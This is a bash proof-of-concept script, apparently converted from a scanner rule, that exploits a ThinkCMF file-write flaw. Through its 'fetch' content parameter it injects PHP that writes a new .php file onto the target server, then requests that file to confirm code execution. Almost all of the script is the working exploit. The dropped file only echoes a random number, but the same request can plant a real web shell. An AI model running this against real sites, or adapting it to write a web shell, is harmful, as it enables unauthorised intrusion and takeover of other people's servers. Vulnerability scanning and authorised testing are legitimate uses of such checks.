#!/bin/bash
# Converted from pocs\thinkcmf-write-shell.yml

r=$(( $RANDOM % (20000 - 10000) + 10000 ))
r1=$(( $RANDOM % (2000000000 - 1000000000) + 1000000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php?a=fetch&content=%3C?php+file_put_contents(%22$r.php%22,%22%3C?php+echo+$r1%3B%22)%3B"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/$r.php"
